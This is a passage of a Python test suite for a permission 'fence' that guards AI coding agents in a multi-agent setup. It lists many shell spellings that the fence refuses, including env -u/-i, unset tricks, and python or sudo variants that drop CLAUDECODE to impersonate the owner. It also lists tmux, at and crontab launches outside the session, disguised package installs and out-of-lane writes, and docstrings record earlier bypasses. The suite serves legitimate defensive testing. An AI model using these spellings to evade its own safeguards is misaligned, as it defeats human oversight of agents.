def v18_2_task_note():
    """v18.2 (K3.4): the kit writes a task note's `state`, `orders`, `holds` and log; the fence refuses the vault a change
    to those four parts of an existing note, reading the new text as the gate does. A new note is the vault's."""
    V18_2_TASK = V14_TASK.replace("state: %(state)s\n", "state: %(state)s\norders: [%(orders)s]\nholds: []\n") + \
        "\n## Log\n\n- 11-12 open\n- 11-13 claimed; orders %(orders)s\n"
    v = VAULT_DIR
    t = v + "/Board/Tasks/p1-bell1/p1-t1205-builders.md"
    three = "wo3"
    note = lambda state="claimed", orders="wo3": V18_2_TASK % {"t": "p1-t1205-builders", "g": "p1-bell1", "block": "bell-rings",
                                                                       "state": state, "what": "rings", "orders": orders}
    touch(t, note())

    def edit(name, old, new, code, rule=None):
        expect(name + " [vault Edit]", VAULT, "Edit", {"file_path": P(t), "old_string": old, "new_string": new}, code, rule)

    def write(name, text, code, rule=None, path=t):
        expect(name + " [vault Write]", VAULT, "Write", {"file_path": P(path), "content": text}, code, rule)

    edit("v18.2 task note: the vault edits a requirement", "as its section says.", "as its section says, loudly.", 0)
    edit("v18.2 task note: the vault never moves the state", "state: claimed", "state: done", 2, "TASK_NOTE")
    write("v18.2 task note: nor by a Write", note(state="proposed done"), 2, "TASK_NOTE")
    edit("v18.2 task note: nor the orders", "orders: [%s]" % three, "orders: [%s, %s]" % (three, "wo4"), 2, "TASK_NOTE")
    edit("v18.2 task note: nor the holds", "holds: []", 'holds: ["[[a-letter]]"]', 2, "TASK_NOTE")
    edit("v18.2 task note: nor a line of the log", "- 11-13 claimed; orders %s\n" % three, "- 11-13 claimed; orders %s\n- 11-14 held\n" % three,
         2, "TASK_NOTE")
    write("v18.2 task note: a note the fence cannot parse is refused", "no front matter at all\n", 2, "TASK_NOTE")
    write("v18.2 task note: a new note is the vault's to write", note(state="planned", orders=""), 0,
          path=v + "/Board/Tasks/p1-bell1/p1-t1206-builders.md")
    touch(t, note(state="planned", orders=""))
    edit("v18.2 task note: planned to open stays the vault's where the kit cannot read it", "state: planned", "state: open", 0)
    touch(t, note(state="open", orders="").replace("component: store", "component: vault"))
    edit("v18.2 task note: a chore is the vault's own to claim", "state: open", "state: claimed", 0)
    edit("v18.2 task note: and to log", "- 11-12 open\n", "- 11-12 open\n- 11-13 claimed\n", 0)
    os.remove(P(t))


def v19_1_board():
    """v19.1 (K3, K5): in a vault with a board record (Board/record/board.json), the record and the goal and task notes it
    renders are the kit's: no agent writes them by any tool; every change is a `factory board` command, run by the agent
    type [board.may] names (today's roles by default), and reading is anyone's (v19.3: the unplanned board too). TASK_NOTE
    and READY stay for a vault not converted yet."""
    v = VAULT_DIR
    marker = v + "/Board/record/board.json"
    t = v + "/Board/Tasks/p1-bell1/p1-t1207-builders.md"
    touch(marker, '{"schema": 1}\n')
    touch(v + "/Board/record/tasks/p1-bell1/p1-t1207-builders.json", "{}\n")
    touch(t, "---\ntype: task\nid: p1-t1207-builders\nstate: open\n---\n<!-- generated -->\n# p1-t1207-builders · rings\n")
    W("v19.1 board: the vault writes no rendered task note", VAULT, P(t), 2, "BOARD")
    expect("v19.1 board: nor edits one [vault Edit]", VAULT, "Edit", {"file_path": P(t), "old_string": "state: open",
                                                                     "new_string": "state: claimed"}, 2, "BOARD")
    W("v19.1 board: nor a goal note", VAULT, P(v + "/Board/Goals/p1-bell1.md"), 2, "BOARD")
    W("v19.1 board: nor a record file", VAULT, P(v + "/Board/record/tasks/p1-bell1/p1-t1207-builders.json"), 2, "BOARD")
    W("v19.1 board: nor a new record file", VAULT, P(v + "/Board/record/gaps/gap1.json"), 2, "BOARD")
    B("v19.1 board: nor by a shell write", VAULT, "echo x >> %s" % P(t), 2, "BOARD")
    B("v19.1 board: nor removes the record", VAULT, "rm -rf %s" % P(v + "/Board/record"), 2, "BOARD")
    W("v19.1 board: the vault still writes its spec", VAULT, P(v + "/Specs/bell.md"), 0)
    B("v19.1 board: the vault sets a task's field by command", VAULT, "factory board set p1-t1207-builders rank=3", 0)
    B("v19.3 board: the vault adds no requirement (the planner's)", VAULT,
      "factory board add requirement p1-t1207-builders 'It rings.'", 2, "BOARD")
    B("v19.3 board: the planner adds a requirement", "planner", "factory board add requirement p1-t1207-builders 'It rings.'", 0)
    B("v19.1 board: and edits a line of a note", VAULT, "factory board edit p1-t1207-builders 'old line' 'new line'", 0)
    B("v19.3 board: the planner edits a line of a note too", "planner",
      "factory board edit p1-t1207-builders 'old line' 'new line'", 0)
    B("v19.3 board: a room edits none", "builders", "factory board edit p1-t1207-builders 'old line' 'new line'", 2, "BOARD")
    B("v19.1 board: the planner adds an order", "planner", "factory board add order p1-t1207-builders builders", 0)
    B("v19.1 board: the inspector rules", "inspector", "factory board rule wo%d confirm" % 3, 0)
    for agent in ("builders", "planner", "vault", "inspector", "millwright"):
        B("v19.1 board: reading is anyone's", agent, "factory board jobs builders", 0)
        B("v19.1 board: and show", agent, "factory board show p1-t1207-builders", 0)
        B("v19.3 board: and the unplanned board (K3)", agent, "factory board unplanned --phase 1", 0)
        B("v22.3 board: and a phase's two lists", agent, "factory board lists 1", 0)
        B("v2.0.0 board: and what an older factory had", agent, "factory board before clock-t2", 0)
        B("v2.0.0 board: and what of it is to be sorted", agent, "factory board sort --all", 0)
        if agent != "planner":
            B("v2.0.0 board: to sort one is the planner's", agent, "factory board sort clock-t2 --close built", 2, "BOARD")
        for what in ("propose", "approve"):
            B("v22.3 board: to %s them is the owner's" % what, agent, "factory board lists 1 %s" % what, 2, "BOARD")
        B("v21.11 board: and the commands' help", agent, "factory board --help", 0)
        B("v21.11 board: and another type's command's", agent, "factory board add goal -h", 0)
    B("v19.3 board: the planner sets a task's field", "planner", "factory board set p1-t1207-builders rank=3", 0)
    B("v19.3 board: the planner sets no priority (the vault's)", "planner", "factory board priority p1-t1207-builders 3", 2,
      "BOARD")
    B("v19.2 board: a room picks its order (the forms are the agents')", "builders", "factory board pick wo%d" % 3, 0)
    B("v19.2 board: and files a run request by its form, the command quoted", "builders",
      "factory board run wo%d --command 'sudo make install' --why 'the service' --where 'built' --cwd /srv "
      "--user root --changes 'installs it' --undo 'make uninstall' --batch p1-bell1-open" % 3, 0)
    B("v19.2 board: the planner picks nothing", "planner", "factory board pick wo%d" % 3, 2, "BOARD")
    B("v19.1 board: nor signs a phase", "builders", "factory board sign 1 open", 2, "BOARD")
    B("v19.1 board: the vault frees no order (the owner's)", VAULT, "factory board free wo%d" % 3, 2, "BOARD")
    B("v19.1 board: an unknown command is no agent's", VAULT, "factory board rewrite p1-t1207-builders", 2, "BOARD")
    for rel in (marker, v + "/Board/record/tasks/p1-bell1/p1-t1207-builders.json", t):
        os.remove(P(rel))
    os.rmdir(P(v + "/Board/record/tasks/p1-bell1"))
    os.rmdir(P(v + "/Board/record/tasks"))
    os.rmdir(P(v + "/Board/record"))


def v19_2_status_letters():
    """v19.2 (K7): no letter carries a status. A new letter written with the Write tool that carries an order's typed
    lines (Order, Stage, Commit, Verdict) or asks for a work package or an inspection is refused, naming the board
    command to use instead; any other letter goes as before."""
    letter = lambda body: "**From:** builders\n**To:** planner\n**Date:** 2026-11-30\n**Subject:** s\n" + body
    W2 = lambda name, agent, box, text, code, rule=None: expect(
        name + " [%s Write]" % agent, agent, "Write",
        {"file_path": P("correspondence/%s/2026-11-30-%s-t2-note.md" % (box, agent)), "content": text}, code, rule)
    W2("v19.2 status letters: a done report is a form", "builders", "planner",
       letter("**Asking for:** awareness, no action\n**Task:** p1-t2-builders\n**Order:** wo%d\n**Stage:** tests\n"
              "**Commit:** abc1234\n" % 3), 2, "STATUS_LETTER")
    W2("v19.2 status letters: a verdict is the board's rule", "inspector", "planner",
       letter("**Asking for:** awareness, no action\n**Task:** p1-t2-builders\n**Verdict:** tests accepted\n"), 2,
       "STATUS_LETTER")
    W2("v19.2 status letters: a work order is an order on the board", "planner", "builders",
       letter("**Asking for:** a work package: the tests stage\n**Task:** p1-t2-builders\n"), 2, "STATUS_LETTER")
    W2("v19.2 status letters: an inspection goes on the inspector's list", "builders", "inspector",
       letter("**Asking for:** an inspection\n**Task:** p1-t2-builders\n"), 2, "STATUS_LETTER")
    W2("v19.2 status letters: a note between rooms still goes", "builders", "readers",
       letter("**Asking for:** awareness, no action\n\nThe parser's interface moved.\n"), 0)


def review_43_owner_shell():
    """The review of #43 (item 1): a `factory` command decides who runs it by CLAUDECODE, which Claude Code sets in
    every agent's shell: absent, the caller is the owner, whose commands skip the readiness gate and are logged as his.
    The fence refuses, for every agent type, a command whose text drops or empties it (env -u, env -i, unset, an empty
    or other assignment) or names it at all; the owner's own shell has no fence."""
    for agent in (VAULT, "builders"):
        for name, cmd in (("env -u", "env -u CLAUDECODE factory board set p1-t1207-builders state=open"),
                          ("env -u, glued", "env -uCLAUDECODE factory board jobs builders"),
                          ("env --unset", "env --unset=CLAUDECODE factory board jobs builders"),
                          ("env -i", "env -i PATH=/usr/bin factory board set p1-t1207-builders state=open"),
                          ("env --ignore-environment", "env --ignore-environment factory board jobs builders"),
                          ("unset first", "unset CLAUDECODE; factory board set p1-t1207-builders state=open"),
                          ("unset in a subshell", "(unset CLAUDECODE && factory board idle builders)"),
                          ("an empty assignment", "CLAUDECODE= factory board set p1-t1207-builders state=open"),
                          ("an empty quoted assignment", "CLAUDECODE='' factory board jobs builders"),
                          ("export empty", "export CLAUDECODE=; factory board jobs builders"),
                          ("through a shell", "bash -c 'unset CLAUDECODE; factory board jobs builders'")):
            B("review #43: %s is refused [%s]" % (name, agent), agent, cmd, 2, "OWNER_SHELL")
        B("review #43: an agent's own factory command still runs [%s]" % agent, agent, "factory board jobs builders", 0)
    B("review #43: env without -u or -i still runs", "builders", "env | grep -c PATH", 0)


def review_43b_owner_shell():
    """The second review of #43 (finding 3): ordinary spellings got past OWNER_SHELL. The fence now reads the text with
    quotes, backslashes and line continuations inside words removed, and reads commands, not words: the name, a prefix
    expansion that lists it (${!CLAUDE@}), and a command that drops the environment (env -i, -, --ignore-env*, -u, by
    any path; exec -c; unset or export -n of a name built at run time; sudo, su) beside a `factory` command it runs; env
    -S always, which hides its command in one word. For agents it refuses what starts a process outside the session, so
    its parents are not the agent's: tmux's subcommands but its reads and a send-keys to its own session, at, batch,
    systemd-run, crontab, screen (OUTSIDE_SESSION). Finding 7: grep may name it; `grep env -i` and an `env -i` that runs
    no `factory` pass."""
    sys.path.insert(0, os.path.dirname(FENCE))
    import factory_config
    own = factory_config.load(CONFIG).session("builders")
    WO = "wo1"
    spellings = (("a backslash in the name", "env -u CLAUDE\\CODE factory board set p1-t1207-builders state=open"),
                 ("empty quotes in the name", 'env -u CLAUDE""CODE factory board set p1-t1207-builders state=open'),
                 ("a quoted part of the name", "env -u 'CLAUDE'CODE factory board set p1-t1207-builders state=open"),
                 ("a line continuation in the name", "env -u CLAUDE\\\nCODE factory board set p1-t1207-builders state=open"),
                 ("a prefix expansion", "unset ${!CLAUDE@}; factory board set p1-t1207-builders state=open"),
                 ("a prefix expansion, quoted apart", 'unset ${!CLAU"DE"@}; factory board sign 3 open'),
                 ("a shorter prefix", "unset ${!CL*}; factory board sign 3 open"),
                 ("export -n of a prefix", "export -n ${!CLAUDE@}; factory board sign 3 open"),
                 ("a name built in a variable", "v=CLAUDE; unset ${v}CODE; factory board sign 3 open"),
                 ("an ANSI-C quoted name", "unset $'CLAUDE\\x43ODE'; factory board sign 3 open"),
                 ("env by its path", "/usr/bin/env -i PATH=/usr/bin factory board sign 3 open"),
                 ("env -S", 'env -S "-i factory board sign 3 open"'),
                 ("env --split-string", "env --split-s='-i factory board sign 3 open'"),
                 ("an abbreviated --ignore-environment", "env --ignore-env factory board sign 3 open"),
                 ("another abbreviation", "env --ig factory board sign 3 open"),
                 ("-i in a cluster", "env -vi factory board sign 3 open"),
                 ("env - by its path", "/bin/env - factory board sign 3 open"),
                 ("exec -c", "exec -c factory board sign 3 open"),
                 ("exec -cl", "exec -cl factory board sign 3 open"),
                 ("inside bash -c", "bash -c 'unset ${!CLAUDE@}; factory board sign 3 open'"),
                 ("in a here-doc to bash", "bash <<'EOF'\nenv -i factory board sign 3 open\nEOF"),
                 ("sudo to oneself", 'sudo -u "$USER" factory board sign 3 open'),
                 ("an owner's script by its own name", "env -i ~/kit/bin/fleet-apply kit v19.1"),
                 ("python, named", "python3 -c \"import os; os.environ.pop('CLAUDE''CODE'); os.execvp('factory', ['factory'])\""))
    for agent in (VAULT, "builders"):
        for name, cmd in spellings:
            B("second review #43: %s is refused [%s]" % (name, agent), agent, cmd, 2, "OWNER_SHELL")
        for name, cmd in (("tmux new-window", "tmux new-window -d 'factory board sign 3 open'"),
                          ("tmux neww", "tmux neww 'factory board free %s'" % WO),
                          ("tmux new-session", "tmux new-session -d -s x 'factory board sign 3 open'"),
                          ("tmux new", "tmux new -d 'factory board sign 3 open'"),
                          ("tmux with no command (new-session)", "tmux"),
                          ("tmux split-window", "tmux split-window 'factory board sign 3 open'"),
                          ("tmux run-shell", "tmux run-shell 'factory board free %s'" % WO),
                          ("tmux run", "tmux run 'factory board free %s'" % WO),
                          ("tmux respawn-pane", "tmux respawn-pane -k 'factory board sign 3 open'"),
                          ("tmux respawn-window", "tmux respawnw -k 'factory board sign 3 open'"),
                          ("tmux if-shell", "tmux if-shell true 'run-shell \"factory board sign 3 open\"'"),
                          ("a read chained to a run", "tmux ls \\; run 'factory board sign 3 open'"),
                          ("tmux -c", "tmux -c 'factory board sign 3 open'"),
                          ("tmux display running a command", "tmux display -p '#(factory board sign 3 open)'"),
                          ("tmux send-keys to another session", "tmux send-keys -t owner: 'factory board sign 3 open' Enter"),
                          ("tmux send to a pane by number", "tmux send -t %0 'factory board sign 3 open' Enter"),
                          ("by its path", "/usr/bin/tmux new-window 'x'"),
                          ("at", "echo 'factory board sign 3 open' | at now"),
                          ("batch", "echo 'factory board sign 3 open' | batch"),
                          ("systemd-run", "systemd-run --user factory board sign 3 open"),
                          ("crontab", "crontab -l | { cat; echo '* * * * * factory board sign 3 open'; } | crontab -"),
                          ("screen", "screen -dm factory board sign 3 open")):
            B("second review #43: %s is refused [%s]" % (name, agent), agent, cmd, 2, "OUTSIDE_SESSION")
        for name, cmd in (("pip install", "pip install numpy"), ("pip3 uninstall", "pip3 uninstall -y numpy"),
                          ("python -m pip", "python3.11 -m pip install -r requirements.txt"), ("uv pip", "uv pip install numpy"),
                          ("conda install", "conda install -y numpy"), ("conda env remove", "conda env remove -n toy_builders"),
                          ("mamba create", "mamba create -n x python"), ("in a chain", "cd store && pip install -e ."),
                          ("by an environment's path", "~/miniconda3/envs/toy_x__3/bin/pip install numpy"),
                          ("by the system's path", "/usr/bin/pip install numpy"),
                          ("conda run", "conda run -n toy_x__3 pip install numpy"),
                          ("conda run python -m pip", "conda run --no-capture-output -p ~/miniconda3/envs/toy_x__3 python -m pip install numpy"),
                          ("past an option's value", "pip --proxy http://127.0.0.1:1 install numpy"),
                          ("conda past an option's value", "conda -n toy_x__3 install numpy"),
                          ("into an environment by --target", "pip install --target ~/miniconda3/envs/toy_x__3/lib/python3.11/site-packages numpy"),
                          ("a target the text does not fix", "pip install --target \"$(cat where)\" numpy"),
                          ("--python names an environment", "pip --python ~/miniconda3/envs/toy_x__3/bin/python install numpy"),
                          ("by conda's own path", "~/miniconda3/bin/pip install numpy"),
                          ("python -mpip", "python3 -mpip install numpy"), ("python -Im pip", "python -Im pip install numpy"),
                          ("python -W past a value", "python -W ignore -m pip install numpy"),
                          ("a throwaway pip with --prefix", TMP + "/try/bin/pip install --prefix ~/miniconda3 numpy"),
                          ("pip's own file by python", "python3 ~/miniconda3/bin/pip install numpy"),
                          ("--dry-run as another option's value", "pip install --log --dry-run numpy"),
                          ("a link to another's pip", TMP + "/pip install numpy"),
                          ("a throwaway pip with --root", TMP + "/try/bin/pip install --root=/srv numpy"),
                          ("a throwaway pip with -t joined", TMP + "/try/bin/pip install -t%s/lib numpy" % P("store")),
                          ("uv past its options", "uv --quiet --directory store pip install numpy"),
                          ("uv pip sync", "uv pip sync requirements.txt"), ("uv add", "uv add numpy"),
                          ("conda run of a shell", "conda run -n toy_x__3 bash -c 'pip install numpy'"),
                          ("pip with a verb the text does not fix", "V=install; pip $V numpy"),
                          ("pip with a verb a command says", "pip $(echo install) numpy"),
                          ("conda with one", "conda $V numpy"), ("uv with one", "uv $V numpy"),
                          ("poetry add", "poetry add numpy"), ("easy_install", "easy_install numpy"),
                          ("conda-env update", "conda-env update -f environment.yml"), ("setup.py install", "python setup.py install"),
                          ("a throwaway pip with options in one word", TMP + "/try/bin/pip install -Ut ~/miniconda3/envs/toy_x__3/lib numpy"),
                          ("python -m poetry", "python -m poetry add numpy"), ("python -m easy_install", "python -m easy_install numpy"),
                          ("poetry past an option's value", "poetry -C store add numpy"), ("pdm", "pdm -p store add numpy"),
                          ("uv run pip", "uv run pip install numpy"), ("poetry run pip", "poetry run pip install numpy"),
                          ("pipenv run python -m pip", "pipenv run python -m pip install numpy"),
                          ("pipx", "pipx install numpy"), ("a throwaway pip told by a variable", "PIP_PREFIX=~/miniconda3 " + TMP + "/try/bin/pip install numpy"),
                          ("a variable set before it", "export PIP_TARGET=~/miniconda3/lib; " + TMP + "/try/bin/pip install numpy"),
                          ("a throwaway pip with --prefix cut short", TMP + "/try/bin/pip install --prefi ~/miniconda3 numpy"),
                          ("a throwaway pip with --target cut short", TMP + "/try/bin/pip install --targ=/srv numpy"),
                          ("a throwaway pip with an option in a variable", "O='--target /srv'; " + TMP + "/try/bin/pip install $O numpy"),
                          ("a throwaway pip with one a command says", TMP + "/try/bin/pip install $(cat opts) numpy"),
                          ("a throwaway pip with one in a version", TMP + "/try/bin/pip install numpy==$V"),
                          ("a throwaway pip with --user", TMP + "/try/bin/pip install --user numpy"),
                          ("pip config set", "pip config set global.index-url http://127.0.0.1/simple"),
                          ("pip config edit, past an option", "python -m pip config --user edit"),
                          ("conda config --add", "conda config --add channels other"),
                          ("conda config --set, joined", "conda config --show --set=channel_priority strict"),
                          ("parallel pip", "parallel -j 2 pip install ::: numpy"), ("ipython -m pip", "ipython -m pip install numpy"),
                          ("pip-sync", "pip-sync requirements.txt"), ("piptools sync", "python -m piptools sync"),
                          ("time -p", "time -p pip install numpy"), ("time -p of a group", "time -p -- { pip install numpy; }"),
                          ("an option's value that is run", "conda -n run install numpy"), ("poetry's too", "poetry -C run add numpy"),
                          ("flock --wait", "flock --wait 9 %s/l pip install numpy" % TMP), ("flock", "flock -w 9 %s/l pip install numpy" % TMP), ("flock -c", "flock %s/l -c 'pip install numpy'" % TMP),
                          ("pixi add", "pixi add numpy"), ("pixi rm", "pixi rm numpy"), ("pixi a", "pixi -q a numpy"),
                          ("pixi global i", "pixi g i ruff"), ("a variable before run", "F=--frozen; uv $F run rm a"), ("pixi --color a", "pixi --color never a numpy"),
                          ("a program that installs", "python3 -c \"import subprocess; subprocess.run('pip install numpy', shell=True)\""),
                          ("one by os.system", "python3 -c \"import os; os.system('pip install numpy')\""), ("one of perl's", "perl -e 'system \"pip install numpy\"; unlink \"a\"'"),
                          ("one by asyncio", "python3 -c \"import asyncio; asyncio.create_subprocess_shell('pip install numpy'); open('a', 'w')\""),
                          ("uv pip into another", "uv pip install --python /srv/e/bin/python numpy"), ("another's python -m pip", "/srv/e/bin/python -m pip install numpy"),
                          ("a brace list", "pip {install,numpy}"), ("uv of one", "uv {run,rm} a"), ("pipenv --rm", "pipenv --rm"), ("pipenv --python", "pipenv --python 3.12"),
                          ("pipx upgrade-all", "pipx upgrade-all"), ("pixi reinstall", "pixi reinstall"), ("ensurepip", "python -m ensurepip --upgrade"),
                          ("poetry config with a value", "poetry config cache-dir /srv")):
            B("v2.0.0 part 2: %s is refused [%s]" % (name, agent), agent, cmd, 2, "INSTALLS")
        for name, cmd in (("conda run", "conda run -n toy_x__3 --no-capture-output rm %s"), ("uv run", "uv run --with numpy -- rm %s"),
                          ("poetry run", "poetry -C store run cp a %s"), ("pdm run of a shell", "pdm run bash -c 'echo x > %s'"),
                          ("conda run of python", "conda run -p /opt/x python -c \"open('%s', 'w')\""), ("pixi run", "pixi run -e dev touch %s"),
                          ("uv run -n, no value", "uv run -n rm %s"), 
                          ("poetry -n run, no value", "poetry -n run cp a %s"), ("uv with a folder named run", "uv --project run run rm %s"),
                          ("pixi's own -m", "pixi run -m ./pixi.toml rm %s"), ("pixi run of one word", "pixi run 'echo x > %s'"),
                          ("pixi r", "pixi r rm %s"), ("uv run - of a program", "uv run - <<'E'\nopen('%s', 'w')\nE"),
                          ("uv 'run', quoted", "uv 'run' rm %s"), ("uv run with a quoted option", "uv run \"--with\" numpy rm %s"),
                          ("uv run on two lines", "uv run\\\n rm %s"),
                          ("uvx python", "uvx python -c \"open('%s', 'w')\""), ("uv tool run", "uv tool run --from x cp a %s"),
                          ("pipx run", "pipx run python -c \"open('%s', 'w')\""),
                          ("flock in asyncio's", "python3 -c \"import asyncio; asyncio.create_subprocess_shell('flock -n l rm %s')\""),
                          ("flock in ruby's", "ruby -e \"Open3.capture2('flock -n l rm %s'); File.write('a', 'b')\""),
                          ("uv run with a plain option", "uv run --frozen rm %s"), ("conda run in another folder", "conda run -n x --cwd /srv rm %s")):
            B("v2.0.0 part 2: a write out of the lane by %s is refused [%s]" % (name, agent), agent, cmd % P("planner/notes.md"), 2, "OUT_OF_LANE")
        for name, cmd in (("uv run with an option nobody listed", "uv run --some-option copy ls"), ("one joined to -C", "poetry -nC /srv run rm a"),
                          ("a folder a variable says", "UV_WORKING_DIRECTORY=/srv uv run rm a"), ("one set before", "export UV_WORKING_DIRECTORY=/srv; uv run rm a"),
                          ("pdm's project", "pdm run -p /srv rm a"), ("a program piped in", "cat a.py | uv run -"),
                          ("xargs uv run rm", "ls | xargs uv run rm"), ("xargs env rm", "ls | xargs env rm"),
                          ("xargs uv run of nothing", "echo rm a | xargs uv run"), ("xargs env of nothing", "echo rm a | xargs env"),
                          ("xargs pip", "echo install numpy | xargs pip"),
                          ("xargs -I of the command", "echo rm | xargs -I{} {} a"),
                          ("xargs -I% env", "echo rm | xargs -I % env % a"), ("a brace list", "{rm,a}"), ("uv run of one", "uv run {rm,a}"), ("xargs flock", "ls | xargs flock %s/l rm" % TMP)):
            B("v2.0.0 part 2: %s is refused [%s]" % (name, agent), agent, cmd, 2, "UNRESOLVED")
        B("v2.0.0 part 2: poetry -C with its folder joined on is refused [%s]" % agent, agent, "poetry -Cother run rm notes.md", 2, "UNRESOLVED")
        B("v2.0.0 part 2: flock with an option the fence does not read is refused [%s]" % agent, agent, "flock -xw 9 %s/l ls" % TMP, 2, "UNRESOLVED")
        for name, cmd in (("pip list", "pip list"), ("flock of a read", "flock -n --wait=9 %s/l ls" % TMP), ("pip show", "python -m pip show numpy"), ("conda list", "conda list -n toy_builders"),
                          ("a dry run", "pip install --dry-run numpy"),
                          ("a throwaway environment's own pip", TMP + "/try/bin/pip install numpy"),
                          ("poetry run a suite", "poetry run python -m pytest -k install tests"), ("uv run", "uv run python tool.py"),
                          ("conda run in one a variable says", "conda run -n \"$E\" --no-capture-output python -m pytest tests"),
                          ("pixi run of a task", "pixi run test"), ("pixi list", "pixi list a"), ("pixi run of a line", "pixi run 'ls docs | head'"),
                          ("xargs grep for a name", "git ls-files | xargs grep -l pip"), ("xargs pip show", "ls | xargs -n1 pip show"),
                          ("xargs -I of a reader", "ls docs | xargs -I{} cat {}"), ("uvx of a tool", "uvx ruff check docs"),
                          ("uvx --version", "uvx --version"), ("uv run --help", "uv run --help"), ("xargs pip index", "echo numpy | xargs -n1 pip index versions"),
                          ("xargs uv pip compile", "ls *.in | xargs -n1 uv pip compile"), ("xargs conda env export", "ls | xargs -I{} conda env export -n {}"),
                          ("a program's string in braces", "python3 -c \"open('%s/x', 'w').write('{name} done')\"" % TMP),
                          ("one of JSON", "python3 -c \"open('%s/x', 'w').write('{} rows, {}')\"" % TMP),
                          ("xargs in a folder of each", "ls | xargs -I{} poetry -C packages/{} check"), ("xargs pip --python", "ls | xargs -I{} pip --python {} list"),
                          ("a count in a program's string", "python3 -c \"open('%s/x', 'w').write(f'{n:,} rows')\"" % TMP),
                          ("xargs uv run -m", "ls tests/test_*.py | xargs uv run -m pytest"), ("xargs conda list of r", "ls | xargs -I{} conda list -n {} r"),
                          ("pip's help", "pip install --help"), ("pip help install", "pip help install"), ("xargs command -v", "ls | xargs -n1 command -v"),
                          ("flock -w10", "flock -w10 %s/l ls" % TMP),
                          ("a note of an install", "python3 -c \"open('%s/x', 'a').write('pip install numpy is asked for by order')\"" % TMP),
                          ("a page's edit that names one", "python3 - <<'E'\nopen('%s/x', 'w').write('the system: `pip install numpy` first'.replace('execute it', 'ask'))\nE" % TMP),
                          ("a page's edit that says subprocess", "python3 - <<'E'\nopen('%s/x', 'w').write('a subprocess. '.replace('x y', 'pip install numpy is refused'))\nE" % TMP),
                          ("a note beside a database", "python3 -c \"c.execute('select 1'); open('%s/x', 'w').write('pip install numpy is asked for')\"" % TMP),
                          ("a note of node's", "node -e \"fs.writeFileSync('%s/x', 'pip install numpy is by order'); /x/.exec(s)\"" % TMP),
                          ("a throwaway python -m pip", TMP + "/try/bin/python -m pip install numpy"),
                          ("a throwaway pip uninstall", TMP + "/try/bin/pip uninstall -y numpy"),
                          ("uv pip into a throwaway", "uv pip install --python " + TMP + "/try/bin/python numpy"),
                          ("a free descriptor", "exec {fd}>%s/l; ls" % TMP),
                          ("xargs uv run of a reader", "ls docs | xargs uv run grep -l kiln"),
                          ("uv with an option before another verb", "uv --some-option tree"),
                          ("uv run --frozen of a pattern", "uv run --frozen pytest tests/test_*.py"),
                          ("conda run of a variable", "conda run -n x --no-capture-output pytest \"$T\""),
                          ("uv run with a cache a variable says", "uv run --cache-dir \"$TMPDIR/c\" --extra \"$X\" -q pytest"),
                          ("uv venv in a folder a variable says", "uv venv \"$TMPDIR/try\""), ("conda activate one", "conda activate \"$E\""),
                          ("poetry elsewhere", "poetry -C \"$D\" run pytest"),
                          ("pip config list", "pip config --user list"), ("conda config --show", "conda config --show channels"),
                          ("poetry config --list", "poetry config --list"),
                          ("poetry show", "poetry show"), ("setup.py --version", "python setup.py --version"),
                          ("a throwaway pip with --pre", TMP + "/try/bin/pip install --pre numpy"),
                          ("into a throwaway folder", "pip install --target %s/lib numpy" % TMP),
                          ("a script's own -m", "python tool.py -m pip install"),
                          ("conda run of a test", "conda run -n toy_x__3 python -m pytest"),
                          ("grep for it", "grep -rn 'pip install' docs/")):
            B("v2.0.0 part 2: %s is not [%s]" % (name, agent), agent, cmd, 0)
        for name, cmd in (("grep for the name", "grep -rn CLAUDECODE bin/"),
                          ("grep env -ri", "grep env -ri src/"),
                          ('grep "env" -i', 'grep "env" -i notes.md'),
                          ("env -i running no factory command", "env -i HOME=$HOME bash -lc 'make test'"),
                          ("git log --grep env -i", "git log --grep env -i"),
                          ("a character class", "grep -rn 'CLAUDE[C]ODE' bin/"),
                          ("tmux's reads", "tmux ls; tmux list-windows -t %s; tmux has-session -t %s" % (own, own)),
                          ("crontab -l", "crontab -l"),
                          ("env -u of another name", "env -u PAGER git log -1"),
                          ("its own factory command", "factory board jobs builders")):
            B("second review #43: %s passes [%s]" % (name, agent), agent, cmd, 0)
    B("second review #43: `env -` hides no write from the fence", "builders", "env - rm %s" % P("planner/notes.md"),
      2, "OUT_OF_LANE")
    # the third review of #43, item 5: a target naming its own session reaches any window of it, the owner's shell
    # among them (review_43c_send_keys); a send-keys with no target passes
    B("second review #43: a send-keys with no target passes", "builders", "tmux send-keys 'hello' Enter", 0)
    B("second review #43: grep naming it beside a drop is refused", "builders",
      "grep -c CLAUDECODE notes.md; unset CLAUDECODE", 2, "OWNER_SHELL")
    B("second review #43: the refusal says how to search for the name", "builders",
      "awk '/CLAUDECODE/' notes.md", 2, "OWNER_SHELL")


def review_43c_searches():
    """The third review of #43, item 4: `rg` and `git grep` were refused where `grep` passed, with the name as their
    pattern; agents search with both. Each passes the fence with the name as its pattern and is still refused when the
    name is elsewhere on the line, or where its option runs a program (rg --pre, git grep -O)."""
    for agent in (VAULT, "builders"):
        for name, cmd in (("rg for the name", "rg -n CLAUDECODE bin/"),
                          ("rg by its path", "/usr/bin/rg CLAUDECODE"),
                          ("git grep for the name", "git grep -n CLAUDECODE"),
                          ("git grep with git's options", "git -C src --no-pager grep -n CLAUDECODE -- bin/")):
            B("third review #43: %s passes [%s]" % (name, agent), agent, cmd, 0)
        for name, cmd in (("rg naming it beside a drop", "rg -c CLAUDECODE notes.md; unset CLAUDECODE"),
                          ("git grep naming it beside a drop",
                           "git grep -n CLAUDECODE; env -u CLAUDECODE factory board jobs builders"),
                          ("rg's --pre", "rg --pre 'env -u CLAUDECODE factory board sign 3 open' CLAUDECODE"),
                          ("git grep's pager", "git grep -O'env -u CLAUDECODE factory board sign 3 open' CLAUDECODE"),
                          ("git, not grep", "git log --grep CLAUDECODE; unset CLAUDECODE")):
            B("third review #43: %s is refused [%s]" % (name, agent), agent, cmd, 2, "OWNER_SHELL")


def review_44d_searches():
    """The fourth review of #44, finding 6: git accepts a long option by any unambiguous prefix, so `git grep --ope=...`
    ran a pager past the fence; and two searches were refused that run nothing (`rg --pre-glob`, `git grep -e<name>`)."""
    for agent in (VAULT, "builders"):
        for name, cmd in (("git grep's pager, abbreviated", "git grep --ope='env -u CLAUDECODE factory board sign 3 open' CLAUDECODE"),
                          ("git grep's pager, shortest", "git grep --o 'env -u CLAUDECODE factory board jobs builders' CLAUDECODE"),
                          ("git grep's pager, abbreviated with =", "git grep --open-files='sh -c x' CLAUDECODE"),
                          ("git grep's pager in a cluster after -e's value", "git grep -n -e x -O'env -u CLAUDECODE factory board jobs builders' CLAUDECODE")):
